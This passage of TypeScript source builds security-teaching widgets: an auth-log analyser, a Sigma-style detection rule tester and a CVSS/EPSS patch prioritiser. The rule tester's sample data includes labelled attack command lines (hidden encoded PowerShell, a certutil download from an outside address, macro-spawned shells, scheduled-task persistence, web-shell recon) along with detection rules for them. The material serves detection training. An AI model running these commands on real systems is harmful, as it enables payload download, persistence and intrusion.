    }
    const flags: Flag[] = [];
    for (const [ip, s] of Object.entries(byIp)) {
      if (s.fail && s.accept.length) flags.push({ level: 'bad', text: `<code>${esc(ip)}</code> failed ${s.fail} time(s) and then <b>logged in as ${esc([...new Set(s.accept)].join(', '))}</b>. Treat the account as compromised: lock it, end its sessions, and look at what it did next (sudo lines, <code>last</code>, its <code>~/.ssh/authorized_keys</code>, new cron jobs).` });
      else if (s.fail >= 5) flags.push({ level: 'warn', text: `<code>${esc(ip)}</code>: ${s.fail} failed logins, no success. Password guessing. fail2ban or sshd's PerSourcePenalties slow it down; turning off password logins ends it.` });
      if (s.penalty) flags.push({ level: 'ok', text: `<code>${esc(ip)}</code>: sshd's built-in penalties already turned away ${s.penalty} connection(s). Good, but it only slows scanners and guessers down; keys-only logins end guessing for good. Trusted addresses that trip it (monitoring, jump hosts) go in PerSourcePenaltyExemptList.` });
      if (s.users.size >= 3) flags.push({ level: 'warn', text: `<code>${esc(ip)}</code> tried ${s.users.size} different user names (${esc([...s.users].slice(0, 6).join(', '))}). Guessing names as well as passwords: an automated scan, not a user with a typo.` });
    }
    if (ok.some((e) => e.kind === 'maxstartups')) flags.push({ level: 'warn', text: 'sshd hit MaxStartups: so many unauthenticated connections at once that it began dropping new ones, which can lock out real users too. Usually a scan or flood; check how many addresses are involved.' });
    if (ok.some((e) => e.kind === 'accept' && e.user === 'root')) flags.push({ level: 'bad', text: 'Someone logged in as root over SSH. Log in as yourself and use sudo, so every action has a name.' });
    if (ok.some((e) => e.kind === 'accept' && /password/.test(e.what))) flags.push({ level: 'warn', text: 'Password logins are allowed on this server. With keys only (PasswordAuthentication no), guessing cannot succeed.' });
    if (ok.some((e) => e.kind === 'sudodeny')) flags.push({ level: 'bad', text: 'A user without sudo rights tried to use it. Harmless curiosity or the first step of someone who just got in: find out which.' });
    const nu = ok.filter((e) => e.kind === 'newuser').map((e) => e.user);
    const ag = ok.filter((e) => e.kind === 'admingroup').map((e) => e.user);
    if (ag.some((u) => nu.includes(u))) flags.push({ level: 'bad', text: `A new account (${esc(ag.filter((u) => nu.includes(u)).join(', '))}) was created and given admin rights within minutes. Legitimate with a ticket; otherwise a classic way to keep access.` });
    if (ok.some((e) => e.kind === 'sudo' && SHELLS.test(e.what))) flags.push({ level: 'warn', text: 'A root shell was opened with sudo. The log ends there; what happened inside it is only in auditd or session recordings, if you have them.' });
    const known = ok.filter((e) => e.level !== '' || !/^Not a line/.test(e.what)).length;
    if (!flags.length) flags.push({ level: 'ok', text: 'Nothing here stands out: key logins, routine sudo, cron. Compare with the account\'s usual hours and source addresses.' });
    const ipRows = Object.entries(byIp).filter(([, s]) => s.fail || s.accept.length || s.invalid || s.penalty).map(([ip, s]) =>
      `<tr><td><code>${esc(ip)}</code></td><td>${s.fail}</td><td>${s.invalid}</td><td>${esc([...s.users].join(', '))}</td><td>${s.penalty}</td><td>${esc([...new Set(s.accept)].join(', ') || '-')}</td></tr>`).join('');
    out.innerHTML = `
      ${flagList(flags)}
      ${ipRows ? `<div class="ex-we-wrap"><table class="ex-we-tab"><thead><tr><th>Source</th><th>Failed</th><th>Unknown users</th><th>Names tried</th><th>Refused by penalty</th><th>Logged in as</th></tr></thead><tbody>${ipRows}</tbody></table></div>` : ''}
      <div class="ex-we-wrap"><table class="ex-we-tab"><thead><tr><th>Time</th><th>Program</th><th>What it means</th></tr></thead><tbody>
      ${evs.map((e, i) => e ? `<tr class="ex-lv-${e.level || 'none'}"><td><code>${esc(e.time.replace(/\.\d+/, ''))}</code></td><td><code>${esc(e.prog)}</code></td><td>${esc(e.what)}</td></tr>` : `<tr class="ex-lv-none"><td colspan="3" class="muted">line ${i + 1}: not a syslog or journal line</td></tr>`).join('')}
      </tbody></table></div>
      <p class="ex-note muted">${known} of ${evs.length} lines recognised.</p>`;
  }
  const p = wirePresets(el, (i) => { ta.value = AUTH_SAMPLES[i].text; render(); });
  ta.addEventListener('input', () => { p.clear(); render(); });
  p.pick(0);
}

/* =====================================================================
   detect: a Sigma-style rule against labelled sample events
   ===================================================================== */

type ProcEv = { Image: string; CommandLine: string; ParentImage: string; User: string; truth: 'malicious' | 'benign'; story: string };
const PROC_EVENTS: ProcEv[] = [
  { Image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CommandLine: 'powershell.exe -NoProfile -File C:\\Scripts\\backup.ps1', ParentImage: 'C:\\Windows\\System32\\svchost.exe', User: 'NT AUTHORITY\\SYSTEM', truth: 'benign', story: 'nightly backup script from Task Scheduler' },
  { Image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CommandLine: 'powershell.exe -nop -w hidden -enc VwByAGkAdABlAC0ASABvAHMAdAAgAGwAYQBiAC0AcwBhAG0AcABsAGUA', ParentImage: 'C:\\Windows\\System32\\cmd.exe', User: 'CONTOSO\\bob', truth: 'malicious', story: 'hidden window, encoded command' },
  { Image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CommandLine: 'powershell.exe Get-Content C:\\Logs\\app.log -Encoding UTF8 -Tail 50', ParentImage: 'C:\\Windows\\explorer.exe', User: 'CONTOSO\\alice', truth: 'benign', story: 'an admin reading a log file' },
  { Image: 'C:\\Windows\\System32\\cmd.exe', CommandLine: 'cmd.exe /c powershell -w hidden -File %TEMP%\\inv.ps1', ParentImage: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', User: 'CONTOSO\\carol', truth: 'malicious', story: 'a Word document starting a shell (macro)' },
  { Image: 'C:\\Windows\\System32\\cmd.exe', CommandLine: 'cmd.exe /c "C:\\Program Files\\Backup\\run.cmd"', ParentImage: 'C:\\Windows\\System32\\services.exe', User: 'NT AUTHORITY\\SYSTEM', truth: 'benign', story: 'backup agent service' },
  { Image: 'C:\\Windows\\System32\\certutil.exe', CommandLine: 'certutil.exe -urlcache -f http://203.0.113.9/a.txt C:\\Users\\bob\\AppData\\Local\\Temp\\a.txt', ParentImage: 'C:\\Windows\\System32\\cmd.exe', User: 'CONTOSO\\bob', truth: 'malicious', story: 'certutil used to download a file' },
  { Image: 'C:\\Windows\\System32\\certutil.exe', CommandLine: 'certutil.exe -verify C:\\certs\\web01.cer', ParentImage: 'C:\\Windows\\System32\\cmd.exe', User: 'CONTOSO\\alice', truth: 'benign', story: 'an admin checking a certificate' },
  { Image: 'C:\\Windows\\System32\\rundll32.exe', CommandLine: 'rundll32.exe C:\\Users\\Public\\x.dll,Start', ParentImage: 'C:\\Windows\\explorer.exe', User: 'CONTOSO\\carol', truth: 'malicious', story: 'a DLL from a public folder' },
  { Image: 'C:\\Windows\\System32\\rundll32.exe', CommandLine: 'rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL desk.cpl', ParentImage: 'C:\\Windows\\explorer.exe', User: 'CONTOSO\\alice', truth: 'benign', story: 'the display settings dialog' },
  { Image: 'C:\\Windows\\System32\\schtasks.exe', CommandLine: 'schtasks.exe /create /tn Updater /tr C:\\Users\\Public\\upd.exe /sc onlogon', ParentImage: 'C:\\Windows\\System32\\cmd.exe', User: 'CONTOSO\\bob', truth: 'malicious', story: 'persistence through a scheduled task' },
  { Image: 'C:\\Windows\\System32\\schtasks.exe', CommandLine: 'schtasks.exe /create /tn "Backup" /tr "C:\\Program Files\\Backup\\run.cmd" /sc daily /st 02:00', ParentImage: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', User: 'CONTOSO\\alice', truth: 'benign', story: 'an admin scheduling the backup' },
  { Image: 'C:\\Windows\\splwow64.exe', CommandLine: 'splwow64.exe 8192', ParentImage: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE', User: 'CONTOSO\\carol', truth: 'benign', story: 'Excel printing' },
  { Image: 'C:\\Windows\\System32\\whoami.exe', CommandLine: 'whoami /all', ParentImage: 'C:\\Windows\\System32\\inetsrv\\w3wp.exe', User: 'IIS APPPOOL\\intranet', truth: 'malicious', story: 'the web server asking who it is (web shell)' },
  { Image: 'C:\\Windows\\System32\\whoami.exe', CommandLine: 'whoami', ParentImage: 'C:\\Windows\\System32\\cmd.exe', User: 'CONTOSO\\alice', truth: 'benign', story: 'an admin checking their account' },
];

const RULES: { label: string; yaml: string }[] = [
  {
    label: 'Encoded PowerShell (too broad)',
    yaml: `title: Encoded PowerShell command
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains: '-enc'
  condition: selection
level: high`,
  },
  {
    label: 'Office starts a shell',
    yaml: `title: Office application starts a shell
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    ParentImage|endswith:
      - '\\winword.exe'
      - '\\excel.exe'
      - '\\powerpnt.exe'
      - '\\outlook.exe'
    Image|endswith:
      - '\\cmd.exe'
      - '\\powershell.exe'
      - '\\wscript.exe'
      - '\\mshta.exe'
  condition: selection
level: high`,
  },
  {
    label: 'LOLBins with a filter',
    yaml: `title: certutil download or rundll32 outside System32
logsource:
  category: process_creation
  product: windows
detection:
  selection_certutil:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains|all:
      - 'urlcache'
      - 'http'
  selection_rundll:
    Image|endswith: '\\rundll32.exe'
  filter_system:
    CommandLine|contains: 'C:\\Windows\\System32\\'
  condition: selection_certutil or (selection_rundll and not filter_system)
level: medium`,
  },
  {
    label: 'Scheduled task persistence',
    yaml: `title: Scheduled task created from a user-writable folder
logsource:
  category: process_creation
  product: windows
detection:
  selection_create:
    Image|endswith: '\\schtasks.exe'
    CommandLine|contains|windash: '/create'
  selection_path:
    CommandLine|contains:
      - '\\Users\\Public\\'
      - '\\AppData\\'
      - '\\Temp\\'
  condition: all of selection_*
level: high`,
  },
  {
    label: 'Recon from a web server',
    yaml: `title: Web server process runs discovery commands
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    ParentImage|endswith: '\\w3wp.exe'
    Image|endswith:
      - '\\whoami.exe'
      - '\\cmd.exe'
      - '\\net.exe'
  condition: selection
level: high`,
  },
];

// A small YAML subset: maps, lists, quoted and plain scalars, comments.
type Y = string | Y[] | { [k: string]: Y };
function parseYaml(text: string): Y {
  const lines = text.replace(/\t/g, '  ').split('\n').map((raw, n) => {
    let s = raw, q = '', cut = s.length;
    for (let i = 0; i < s.length; i++) {
      const c = s[i];
      if (q) { if (c === q) q = ''; }
      else if (c === "'" || c === '"') q = c;
      else if (c === '#' && (i === 0 || /\s/.test(s[i - 1]))) { cut = i; break; }
    }
    s = s.slice(0, cut).replace(/\s+$/, '');
    return { ind: s.length - s.trimStart().length, s: s.trim(), n: n + 1 };
  }).filter((l) => l.s);
  let i = 0;
  const scalar = (v: string): Y => {
    v = v.trim();
    if (v.startsWith('[') && v.endsWith(']')) return splitFlow(v.slice(1, -1)).map(scalar);
    if (v.startsWith("'") && v.endsWith("'") && v.length > 1) return v.slice(1, -1).replace(/''/g, "'");
    if (v.startsWith('"') && v.endsWith('"') && v.length > 1) return v.slice(1, -1).replace(/\\"/g, '"').replace(/\\\\/g, '\\');
    return v;
  };
  function splitFlow(s: string) {
    const out: string[] = []; let q = '', cur = '';
    for (const c of s) {
      if (q) { cur += c; if (c === q) q = ''; }
      else if (c === "'" || c === '"') { q = c; cur += c; }
      else if (c === ',') { out.push(cur); cur = ''; }
      else cur += c;
    }
    if (cur.trim()) out.push(cur);
    return out.map((x) => x.trim());
  }
  function block(ind: number): Y {
    if (i >= lines.length) return '';
    if (lines[i].s.startsWith('- ') || lines[i].s === '-') {
      const arr: Y[] = [];
      while (i < lines.length && lines[i].ind === ind && (lines[i].s.startsWith('- ') || lines[i].s === '-')) {
        const rest = lines[i].s.slice(1).trim();
        const kv = rest.match(/^([^'":]+?):(?:\s+(.*))?$/);
        if (kv) {
          // "- key: value" starts a map inside the list
          lines[i] = { ind: ind + 2, s: rest, n: lines[i].n };
          arr.push(block(ind + 2));
        } else { i++; arr.push(rest ? scalar(rest) : block(lines[i]?.ind ?? ind + 2)); }
      }
      return arr;
    }
    const obj: { [k: string]: Y } = {};
    while (i < lines.length && lines[i].ind === ind && !lines[i].s.startsWith('- ')) {
      const m = lines[i].s.match(/^([^'":]+?|'[^']*'|"[^"]*"):(?:\s+(.*))?$/);
      if (!m) throw new Error(`line ${lines[i].n}: expected "key: value"`);
      const key = String(scalar(m[1])); i++;
      if (m[2] !== undefined && m[2] !== '') obj[key] = scalar(m[2]);
      else if (i < lines.length && lines[i].ind > ind) obj[key] = block(lines[i].ind);
      else if (i < lines.length && lines[i].ind === ind && lines[i].s.startsWith('- ')) obj[key] = block(ind);
      else obj[key] = '';
    }
    if (i < lines.length && lines[i].ind > ind) throw new Error(`line ${lines[i].n}: unexpected indentation`);
    return obj;
  }
  const doc = block(lines[0]?.ind ?? 0);
  if (i < lines.length) throw new Error(`line ${lines[i].n}: could not read this line`);
  return doc;
}

// Matching one field value, Sigma style: case-insensitive, * and ? wildcards.
function sigmaValue(pattern: string, mods: string[], value: string): boolean {
  if (mods.includes('re')) { try { return new RegExp(pattern, mods.includes('i') ? 'i' : '').test(value); } catch { return false; } }
  const cased = mods.includes('cased');
  const variants = mods.includes('windash') && /^[-/]/.test(pattern.trimStart()) ? ['-', '/', '\u2013', '\u2014'].map((d) => pattern.replace(/^(\s*)[-/]/, `$1${d}`)) : [pattern];
  return variants.some((p) => {
    // Sigma escapes: \* and \? are a literal * and ?, \\ is one backslash;
    // any other backslash (Windows paths) is literal.
    let rx = '';
    for (let k = 0; k < p.length; k++) {
      const c = p[k];
      if (c === '\\' && (p[k + 1] === '*' || p[k + 1] === '?' || p[k + 1] === '\\')) { rx += '\\' + p[++k]; continue; }
      if (c === '*') rx += '.*';
      else if (c === '?') rx += '.';
      else rx += c.replace(/[.+^${}()|[\]\\]/g, '\\$&');
    }
    const pre = mods.includes('contains') || mods.includes('endswith') ? '' : '^';
    const post = mods.includes('contains') || mods.includes('startswith') ? '' : '$';
    return new RegExp(pre + rx + post, cased ? 's' : 'is').test(value);
  });
}
function matchSelection(sel: Y, ev: Record<string, string>): boolean {
  if (Array.isArray(sel)) return sel.some((s) => (typeof s === 'string' ? Object.values(ev).some((v) => sigmaValue(s, ['contains'], v)) : matchSelection(s, ev)));
  if (typeof sel === 'string') return Object.values(ev).some((v) => sigmaValue(sel, ['contains'], v));
  return Object.entries(sel).every(([key, want]) => {
    const [field, ...mods] = key.split('|');
    const have = ev[field];
    if (mods.includes('exists')) return (have !== undefined) === (String(want).toLowerCase() === 'true');
    if (have === undefined) return false;
    const vals = Array.isArray(want) ? (want as Y[]).map(String) : [String(want)];
    return mods.includes('all') ? vals.every((v) => sigmaValue(v, mods, have)) : vals.some((v) => sigmaValue(v, mods, have));
  });
}
// Condition: not > and > or, parentheses, "1 of x*", "all of x*", "them".
function evalCondition(cond: string, names: string[], hit: (n: string) => boolean): boolean {
  const toks = cond.match(/\(|\)|[\w*]+/g) || [];
  let p = 0;
  const peek = () => toks[p]?.toLowerCase();
  const expand = (pat: string) => {
    const rx = new RegExp('^' + (pat === 'them' ? '.*' : pat.replace(/\*/g, '.*')) + '$');
    const got = names.filter((n) => rx.test(n) && !(pat === 'them' && n.startsWith('_')));
    if (!got.length) throw new Error(`no selection matches "${pat}"`);
    return got;
  };
  function primary(): boolean {
    const t = toks[p++];
    if (t === undefined) throw new Error('the condition ends too early');
    if (t === '(') { const v = or(); if (toks[p++] !== ')') throw new Error('missing )'); return v; }
    if (t.toLowerCase() === 'not') return !primary();
    if ((t === '1' || t.toLowerCase() === 'all') && peek() === 'of') { p++; const g = expand(toks[p++] || ''); return t === '1' ? g.some(hit) : g.every(hit); }
    if (!names.includes(t)) throw new Error(`"${t}" is not a selection in this rule`);
    return hit(t);
  }
  function and(): boolean { let v = primary(); while (peek() === 'and') { p++; const r = primary(); v = v && r; } return v; }
  function or(): boolean { let v = and(); while (peek() === 'or') { p++; const r = and(); v = v || r; } return v; }
  const v = or();
  if (p < toks.length) throw new Error(`unexpected "${toks[p]}" in the condition`);
  return v;
}
const base = (p: string) => p.split('\\').pop() || p;

function detectExplorer(el: HTMLElement) {
  el.innerHTML = `
    <div class="ex-head">Detection rule tester <span class="muted">edit the rule; ${PROC_EVENTS.length} process events, each labelled malicious or benign, are matched as you type</span></div>
    ${presets(RULES.map((r) => r.label))}
    <textarea class="ex-we-in" rows="14" spellcheck="false" aria-label="Sigma-style rule"></textarea>
    <div class="ex-dt-out" aria-live="polite"></div>
    <p class="ex-note muted">A subset of Sigma: fields of one selection must all match, values in a list are alternatives, matching ignores case, <code>*</code> is a wildcard. Modifiers: contains, startswith, endswith, all, re, windash, cased, exists. Conditions: and, or, not, parentheses, <code>1 of x_*</code>, <code>all of x_*</code>, <code>them</code>.</p>`;
  const ta = el.querySelector<HTMLTextAreaElement>('.ex-we-in')!;
  const out = el.querySelector<HTMLElement>('.ex-dt-out')!;
  function render() {
    let det: { [k: string]: Y };
    let names: string[] = [];
    let cond = '';
    try {
      const doc = parseYaml(ta.value) as { [k: string]: Y };
      det = (doc && typeof doc === 'object' && !Array.isArray(doc) ? doc.detection : undefined) as { [k: string]: Y };
      if (!det || typeof det !== 'object' || Array.isArray(det)) throw new Error('no "detection:" section');
      cond = Array.isArray(det.condition) ? (det.condition as Y[]).map(String).join(' or ') : String(det.condition || '');
      if (!cond) throw new Error('no "condition:" in the detection section');
      names = Object.keys(det).filter((k) => k !== 'condition' && k !== 'timeframe');
      evalCondition(cond, names, () => false);
    } catch (e) {
      out.innerHTML = `<ul class="ex-we-flags"><li class="bad"><b>${ico('close')}</b> ${esc((e as Error).message)}</li></ul>`;
      return;
    }
    const res = PROC_EVENTS.map((ev) => {
      const rec: Record<string, string> = { Image: ev.Image, CommandLine: ev.CommandLine, ParentImage: ev.ParentImage, User: ev.User };
      const hits = names.filter((n) => matchSelection(det[n], rec));
      return { ev, hits, alert: evalCondition(cond, names, (n) => hits.includes(n)) };
    });
    const tp = res.filter((r) => r.alert && r.ev.truth === 'malicious').length;
    const fp = res.filter((r) => r.alert && r.ev.truth === 'benign').length;
    const fn = res.filter((r) => !r.alert && r.ev.truth === 'malicious').length;
    const flags: Flag[] = [];
    if (tp + fp === 0) flags.push({ level: 'warn', text: 'The rule fires on nothing. Check field names (Image, CommandLine, ParentImage, User) and backslashes in paths.' });
    else flags.push({ level: fp ? 'warn' : 'ok', text: `${tp + fp} alert(s): <b>${tp}</b> on malicious events, <b>${fp}</b> false positive(s).${fp ? ' Each false positive is an analyst\'s time, every time it happens: tighten the selection or add a filter.' : ''}` });
    flags.push({ level: 'ok', text: `${fn} malicious event(s) in this sample are not caught by this rule. That is normal: one rule covers one behaviour, and other rules cover the rest.` });
    out.innerHTML = `${flagList(flags)}
      <div class="ex-we-wrap"><table class="ex-we-tab"><thead><tr><th>Result</th><th>Process</th><th>Parent</th><th>Command line</th><th>Really</th></tr></thead><tbody>
      ${res.map(({ ev, hits, alert }) => {
        const kind = alert ? (ev.truth === 'malicious' ? 'true positive' : 'false positive') : ev.truth === 'malicious' ? 'missed' : '';
        const lv = kind === 'true positive' ? 'ok' : kind === 'false positive' ? 'warn' : kind === 'missed' ? 'bad' : 'none';
        return `<tr class="ex-lv-${lv}"><td>${alert ? '<b>alert</b>' : '-'}${kind ? `<br><span class="muted">${kind}</span>` : ''}${hits.length ? `<br><span class="muted">${esc(hits.join(', '))}</span>` : ''}</td><td><code>${esc(base(ev.Image))}</code></td><td><code>${esc(base(ev.ParentImage))}</code></td><td class="ex-we-v">${esc(ev.CommandLine)}</td><td>${ev.truth}<br><span class="muted">${esc(ev.story)}</span></td></tr>`;
      }).join('')}
      </tbody></table></div>`;
  }
  const p = wirePresets(el, (i) => { ta.value = RULES[i].yaml; render(); });
  ta.addEventListener('input', () => { p.clear(); render(); });
  p.pick(0);
}

/* =====================================================================
   cvss: CVSS 4.0 score, then EPSS, KEV and context to a tier
   ===================================================================== */

const CV_METRICS: { k: string; name: string; opts: [string, string][]; group: string }[] = [
  { k: 'AV', name: 'Attack vector', group: 'Exploitability', opts: [['N', 'Network'], ['A', 'Adjacent'], ['L', 'Local'], ['P', 'Physical']] },
  { k: 'AC', name: 'Attack complexity', group: 'Exploitability', opts: [['L', 'Low'], ['H', 'High']] },
  { k: 'AT', name: 'Attack requirements', group: 'Exploitability', opts: [['N', 'None'], ['P', 'Present']] },
  { k: 'PR', name: 'Privileges required', group: 'Exploitability', opts: [['N', 'None'], ['L', 'Low'], ['H', 'High']] },
  { k: 'UI', name: 'User interaction', group: 'Exploitability', opts: [['N', 'None'], ['P', 'Passive'], ['A', 'Active']] },
  { k: 'VC', name: 'Confidentiality', group: 'Vulnerable system', opts: [['H', 'High'], ['L', 'Low'], ['N', 'None']] },
  { k: 'VI', name: 'Integrity', group: 'Vulnerable system', opts: [['H', 'High'], ['L', 'Low'], ['N', 'None']] },
  { k: 'VA', name: 'Availability', group: 'Vulnerable system', opts: [['H', 'High'], ['L', 'Low'], ['N', 'None']] },
  { k: 'SC', name: 'Confidentiality', group: 'Subsequent systems', opts: [['H', 'High'], ['L', 'Low'], ['N', 'None']] },
  { k: 'SI', name: 'Integrity', group: 'Subsequent systems', opts: [['H', 'High'], ['L', 'Low'], ['N', 'None']] },
  { k: 'SA', name: 'Availability', group: 'Subsequent systems', opts: [['H', 'High'], ['L', 'Low'], ['N', 'None']] },
  { k: 'E', name: 'Exploit maturity', group: 'Threat', opts: [['X', 'Not set'], ['A', 'Attacked'], ['P', 'PoC'], ['U', 'Unreported']] },
];
type Finding = { label: string; vec: string; epss: number; kev: boolean; exposure: 'internet' | 'internal' | 'isolated'; asset: 'critical' | 'high' | 'normal' | 'low'; fix: boolean; what: string };
const FINDINGS: Finding[] = [
  { label: 'VPN appliance, auth bypass', vec: 'CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H/E:A', epss: 0.94, kev: true, exposure: 'internet', asset: 'critical', fix: true, what: 'Remote code execution in the VPN gateway, exploited in the wild.' },
  { label: 'Library on an internal tool', vec: 'CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N', epss: 0.004, kev: false, exposure: 'internal', asset: 'low', fix: true, what: 'A "critical" in a parsing library used by a build-cache tool on the internal network.' },
  { label: 'Web server, HTTP/2 DoS', vec: 'CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N/E:A', epss: 0.82, kev: true, exposure: 'internet', asset: 'high', fix: true, what: 'A denial of service in the public web server; scores only High, but attackers use it.' },
  { label: 'Desktop app, malicious file', vec: 'CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:A/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N/E:P', epss: 0.21, kev: false, exposure: 'internal', asset: 'normal', fix: true, what: 'Opening a crafted file in a PDF reader runs code; a proof of concept is public.' },
  { label: 'Kernel, local privilege escalation', vec: 'CVSS:4.0/AV:L/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N', epss: 0.03, kev: false, exposure: 'internet', asset: 'high', fix: true, what: 'A local user on a public web server can become root.' },
];
const sev4 = (s: number) => (s === 0 ? 'None' : s < 4 ? 'Low' : s < 7 ? 'Medium' : s < 9 ? 'High' : 'Critical');
function parseVec4(v: string): Record<string, string> | null {
  const m = v.trim().match(/^CVSS:4\.0\/(.+)$/i);
  if (!m) return null;
  const sel: Record<string, string> = {};
  for (const part of m[1].split('/')) { const [k, x] = part.split(':'); if (!k || !x) return null; sel[k.toUpperCase()] = x.toUpperCase(); }
  for (const mt of CV_METRICS) {
    if (mt.k === 'E') { if (sel.E && !mt.opts.some(([o]) => o === sel.E)) return null; continue; }
    if (!mt.opts.some(([o]) => o === sel[mt.k])) return null;
  }
  return sel;
}
const vecOf = (sel: Record<string, string>) => 'CVSS:4.0/' + CV_METRICS.filter((m) => !(m.k === 'E' && (sel.E || 'X') === 'X')).map((m) => `${m.k}:${sel[m.k]}`).join('/');
function tierOf(f: { score: number; epss: number; kev: boolean; exposure: string; asset: string; fix: boolean }) {
  if (f.kev && f.exposure === 'internet') return { tier: 'P1', due: '7 days', why: 'on KEV and internet-facing' };
  if (f.kev) return { tier: 'P2', due: '30 days', why: 'on KEV' };
  if (f.epss >= 0.1 && f.exposure === 'internet') return { tier: 'P2', due: '30 days', why: `EPSS ${(f.epss * 100).toFixed(0)}% and internet-facing` };
  if (f.score >= 7 && f.fix && (f.asset === 'high' || f.asset === 'critical')) return { tier: 'P3', due: '90 days', why: `${sev4(f.score).toLowerCase()} CVSS, fix available, ${f.asset} asset` };
  return { tier: 'P4', due: 'next routine patch cycle', why: 'none of the rules above apply' };
}

function cvssExplorer(el: HTMLElement) {
  const groups = [...new Set(CV_METRICS.map((m) => m.group))];
  el.innerHTML = `
    <div class="ex-head">CVSS 4.0 and EPSS prioritiser <span class="muted">score the vulnerability, then add what only you know</span></div>
    ${presets(FINDINGS.map((f) => f.label))}
    <label class="ex-field ex-cv-vecrow">vector <input type="text" class="ex-cv-vec" spellcheck="false" aria-label="CVSS 4.0 vector"></label>
    <div class="ex-cv-grid">${groups.map((g) => `<div class="ex-cv-group"><div class="ex-step-h">${g}</div>${CV_METRICS.filter((m) => m.group === g).map((m) => `
      <div class="ex-cv-m"><span class="ex-cv-name">${m.name} <code>${m.k}</code></span><div class="ex-seg" role="group" aria-label="${m.name}">${m.opts.map(([o, l]) => `<button type="button" data-k="${m.k}" data-v="${o}">${l}</button>`).join('')}</div></div>`).join('')}</div>`).join('')}</div>
    <div class="ex-cv-score" aria-live="polite"></div>
    <div class="ex-step-h">Context</div>
    <div class="ex-row ex-cv-ctx">
      <label class="ex-field">EPSS % <input type="number" class="ex-cv-epss" min="0" max="100" step="0.1"></label>
      <label><input type="checkbox" class="ex-cv-kev"> on CISA KEV</label>
      <label><input type="checkbox" class="ex-cv-fix"> fix available</label>
      <label class="ex-field">exposure <select class="ex-cv-exp"><option value="internet">internet-facing</option><option value="internal">internal</option><option value="isolated">isolated</option></select></label>
      <label class="ex-field">asset <select class="ex-cv-asset"><option value="critical">critical</option><option value="high">high</option><option value="normal">normal</option><option value="low">low</option></select></label>
    </div>
    <div class="ex-cv-out" aria-live="polite"></div>
    <p class="ex-note muted">Scores use FIRST's reference CVSS 4.0 algorithm. Tiers follow the policy in this note: P1 on KEV and internet-facing (7 days); P2 on KEV, or EPSS at least 10% and internet-facing (30 days); P3 high or critical CVSS with a fix, on a high or critical asset (90 days); P4 everything else.</p>`;
  const vecIn = el.querySelector<HTMLInputElement>('.ex-cv-vec')!;
  const epssIn = el.querySelector<HTMLInputElement>('.ex-cv-epss')!;
  const kevIn = el.querySelector<HTMLInputElement>('.ex-cv-kev')!;
  const fixIn = el.querySelector<HTMLInputElement>('.ex-cv-fix')!;
  const expIn = el.querySelector<HTMLSelectElement>('.ex-cv-exp')!;
  const assetIn = el.querySelector<HTMLSelectElement>('.ex-cv-asset')!;
  let sel: Record<string, string> = parseVec4(FINDINGS[0].vec)!;
  const score = (s: Record<string, string>) => cvss4Score(s) as number;
  function render(fromVec = false) {
    if (!fromVec) vecIn.value = vecOf(sel);
    vecIn.classList.remove('bad');
    el.querySelectorAll<HTMLButtonElement>('.ex-cv-grid button').forEach((b) => b.classList.toggle('on', (sel[b.dataset.k!] || 'X') === b.dataset.v));
    const s = score(sel);
    const name = (sel.E || 'X') === 'X' ? 'CVSS-B' : 'CVSS-BT';
    el.querySelector('.ex-cv-score')!.innerHTML = `<p class="ex-we-title"><b>${s.toFixed(1)}</b> ${sev4(s)} <span class="muted">${name}${name === 'CVSS-B' ? ': base metrics only, as most databases publish it' : ': base plus threat (exploit maturity)'}</span></p>`;
    const epss = Math.min(100, Math.max(0, Number(epssIn.value) || 0)) / 100;
    const ctx = { score: s, epss, kev: kevIn.checked, exposure: expIn.value, asset: assetIn.value, fix: fixIn.checked };
    const t = tierOf(ctx);
    const flags: Flag[] = [{ level: t.tier === 'P1' ? 'bad' : t.tier === 'P2' ? 'warn' : 'ok', text: `<b>${t.tier}</b>, fix within <b>${t.due}</b>: ${t.why}.` }];
    if (s >= 9 && (t.tier === 'P4' || t.tier === 'P3')) flags.push({ level: 'ok', text: `Critical by CVSS, but ${t.tier}: nobody is known to exploit it, and ${ctx.exposure === 'internet' ? 'the asset matters little' : 'the asset is not reachable from the internet'}. The score measures the flaw, not your risk.` });
    if (s < 7 && (t.tier === 'P1' || t.tier === 'P2')) flags.push({ level: 'warn', text: `Only ${sev4(s)} by CVSS, yet ${t.tier}: attackers use it, and they do not care about the score.` });
    if (ctx.kev && sel.E !== 'A') flags.push({ level: 'warn', text: 'It is on KEV, so set Exploit maturity to Attacked: the threat metric then lowers no score.' });
    if (!ctx.kev && sel.E === 'A') flags.push({ level: 'warn', text: 'Exploit maturity says Attacked, but KEV is not ticked. Check KEV and your threat intelligence; KEV is incomplete.' });
    if (ctx.epss >= 0.1 && ctx.exposure !== 'internet') flags.push({ level: 'ok', text: `EPSS ${(epss * 100).toFixed(0)}% is high, but this host is ${ctx.exposure}. If it becomes reachable (a new firewall rule, a VPN user), the tier changes.` });
    if (ctx.exposure === 'isolated') flags.push({ level: 'ok', text: 'Isolated systems still get patched, at the next cycle: "isolated" networks tend to stop being isolated.' });
    // Comparison of the built-in findings: by score versus by tier.
    const rows = FINDINGS.map((f) => { const fs = score(parseVec4(f.vec)!); return { f, s: fs, t: tierOf({ score: fs, epss: f.epss, kev: f.kev, exposure: f.exposure, asset: f.asset, fix: f.fix }) }; });
    const byScore = [...rows].sort((a, b) => b.s - a.s);
